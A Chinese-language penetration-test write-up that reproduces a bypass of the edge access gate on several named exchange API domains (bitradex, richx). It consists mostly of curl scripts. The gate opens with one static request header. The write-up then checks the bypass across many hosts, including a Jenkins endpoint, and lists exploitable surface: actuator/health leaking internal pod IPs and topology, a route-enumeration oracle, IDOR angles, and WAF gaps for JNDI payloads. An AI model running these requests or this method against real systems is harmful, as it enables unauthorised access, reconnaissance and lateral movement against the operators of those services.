## 场景与判据

生产 / 白标 / 测试三类 API ingress 域名，前方挂了两家不同的边缘：

- Cloudflare（响应含 `server: cloudflare` + `cf-ray`）
- Tencent EdgeOne（响应无 cf 头，403 体长可为 0）

裸请求（任意路径、任意方法、任意 UA、任意出口 IP）统一被边缘拦掉，两种典型基线：

```
HTTP/2 403
content-type: text/plain
content-length: 3
server: cloudflare
cf-ray: ...
body: 403
```

```
HTTP/2 403
content-type: text/plain
content-length: 21
body: pls use vpn            # 测试环境族文案，易被误判成"按源 IP allowlist、必须 VPN"
```

关键特征：**响应里没有任何应用层头**（没有 `x-trace-id` / `api-path` / `set-cookie` / 业务 JSON），请求根本没到源站。

实测结论：所谓"客户端身份门"只校验一个静态自定义请求头，与源 IP 完全无关。

## 前置条件

- 目标公网可达；无需账号 / token / Cookie。
- 头名必须**全小写** `check_agent`，值必须**精确** `app_traffic`（区分大小写）。
- 同一请求头在 Cloudflare 与 Tencent EdgeOne 上同样生效（两家边缘、三个 zone 已交叉验证）。
- 不需要特定出口 IP。

## 复现步骤

### 0) 基线：确认门禁存在

```bash
T=app.bitradex-test.com
curl -sk --noproxy '*' --max-time 30 -D - -o /dev/null "https://$T/v1/app/public/app-info/versions"
# 期望：HTTP/2 403，content-type: text/plain，content-length: 21，正文 "pls use vpn"
# Cloudflare 族则常见 content-length: 3 + server: cloudflare/cf-ray，正文 "403"
```

### 1) 加一个静态头，403 → 应用层 200

```bash
curl -sk --noproxy '*' --max-time 30 \
  -H 'check_agent: app_traffic' \
  -D - "https://$T/v1/app/public/app-info/versions"
# 期望：HTTP/2 200，application/json
# 响应头出现 api-path: /public/app-info/versions 与 x-trace-id: <hex>
# 正文 {"code":0,"msg":"Success.","data":[{"client":"android-google-play",...}]}
```

`api-path` / `x-trace-id` 是后端网关生成的应用层头，**出现它们才能证明 200 不是边缘伪造**。

### 2) 判据三条（必须同时成立）

```bash
# a) 命中 public 接口 → 业务 JSON
curl -sk --noproxy '*' -H 'check_agent: app_traffic' \
  "https://$T/v1/app/public/app-info/versions" -o /dev/null -w '%{http_code} %{size_download}\n'
# 200，body > 1KB

# b) 随机路径 → 后端 404（不是边缘 403），证明已穿门
curl -sk --noproxy '*' -H 'check_agent: app_traffic' \
  "https://$T/v1/__probe_nonexistent_7391"
# 期望 Spring/WebFlux JSON：{"timestamp":...,"path":"/v1/__probe_nonexistent_7391","status":404,"error":"Not Found","requestId":...}
# 测试环境族常见 nginx 404（548B）同样算穿门

# c) private 路由无 token → 应用层 401（说明只是业务鉴权，不是边缘）
curl -sk --noproxy '*' -H 'check_agent: app_traffic' \
  "https://$T/v1/user/getUserInfoByIds/84026530883"
# 期望 200 {"code":401,"msg":"Token expire."} 或网关 401
```

### 3) 阴性对照（防误报，必做）

```bash
for V in web_traffic app APP_TRAFFIC; do
  curl -sk --noproxy '*' -H "check_agent: $V" -o /dev/null \
    -w "check_agent:$V -> %{http_code}\n" "https://$T/v1/app/public/app-info/versions"
done
curl -sk --noproxy '*' -H 'Check-Agent: app_traffic' -o /dev/null \
  -w "Check-Agent(case) -> %{http_code}\n" "https://$T/v1/app/public/app-info/versions"
# 期望全部仍为 403；任一 200 则判据不成立（不是这个头）
```

### 4) 出口无关性（排除 IP 白名单误判）

```bash
for P in "" "http://PROXY1" "http://PROXY2"; do
  if [ -z "$P" ]; then X="--noproxy *"; else X="-x $P"; fi
  curl -sk $X -H 'check_agent: app_traffic' -o /dev/null \
    -w "${P:-direct} -> %{http_code}\n" "https://$T/v1/app/public/app-info/versions"
done
# 直连 + 至少 2 个不同出口均 200，才能排除"该出口被单独放行"
```

### 5) 同一头横向验证其它后缀（批量确认是门而非单点）

```bash
for H in app.bitradexapp.com app.richx.net sws.richx.net fws.richx.net \
         sws.bitradex-test.com fws.bitradex-test.com api.bitradex-test.com \
         jenkins-app.bitradex-test.com; do
  a=$(curl -sk --noproxy '*' --max-time 20 -o /dev/null -w '%{http_code}' "https://$H/")
  b=$(curl -sk --noproxy '*' --max-time 20 -H 'check_agent: app_traffic' -o /dev/null -w '%{http_code}' "https://$H/")
  echo "$H  bare=$a  with-header=$b"
done
```

判读：`bare=403 → with-header=404/200` 即穿门。实测还包括 `jenkins-app.*` 从 403 变 **530 error code: 1033**——530/1033 是 CF tunnel 层错误，说明请求确实越过了边缘身份门、到 tunnel 但后端未起，同样算"门被穿过"。

## 穿门后的可利用面

- `/v1/<svc>/public/**`：通常直接出业务数据（`app-info/versions` 无鉴权）。
- `/v1/<svc>/private/**`：无 token 返回 `{"code":401,"msg":"Token expire."}`，即只是应用鉴权挡住 → 转"匿名可达接口 + IDOR/参数"思路。
- **`/actuator/health` 匿名可读**：实测泄露 `kubernetes.podIp` / `hostIp` / `podName` 与 `redis.cluster_size`，直接给出内网段与拓扑，可作为横向起点。`/actuator/env`、`/actuator/heapdump` 实测仍 404（未暴露）。
- 未知路径的 404 有 `requestId` / `x-trace-id`，可作路由枚举 oracle：404 不存在、401 存在且需鉴权、其他 code 存在且可达。
- `api-path` 响应头回显实际命中的后端路径，便于校准网关改写规则。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 加头仍 403 | 头名写成大写/驼峰被中间层改写；值写成 `web_traffic` / `app`；头被本地代理剥掉（试 `--noproxy '*'`） |
| 加头仍 403 但换出口就通 | 目标真的是 IP allowlist，不是头门禁 |
| 加头 200 但无 `x-trace-id` / `api-path` | 边缘直接回静态 200，未到源站；用随机路径 404 复核 |
| 530 / error code 1033 | CF tunnel 后端未起（门已穿过），换域名继续 |
| 偶发 403/444 | CF 对该 UA/路径另有规则；换浏览器 UA、降频到 ≤3 req/s |
| 504 / 超时 | 已到应用层但后端慢，改打更轻的 public 路径 |

## 方法论迁移

任何"裸请求恒 403、body 仅 3B 或 21B 纯文本、无应用层响应头"的边缘域名：

1. 先从客户端配置/公开仓库/前端 JS 里找 ingress 域名与自定义头线索（本例头名与值来自公开客户端自动化配置的 prod 段）。
2. 对候选头名 × 精确值做小字典枚举，头名大小写各试一遍。
3. 用「响应出现 trace/业务头 + 随机路径后端 404 + private 路径应用层 401」三重证据确认不是边缘伪造。
4. 换出口复测排除 IP 白名单；再用同头批量打同族域名，判断是单点还是全域统一门。

注意：EdgeOne 域名的 WAF 规则弱于 Cloudflare 族（实测 EdgeOne 不拦 JNDI 载荷，CF 族仍按 `.ai` 同规则拦 `${jndi:` 与 XML XXE），穿门后同一载荷在两家边缘的结果会不一致。
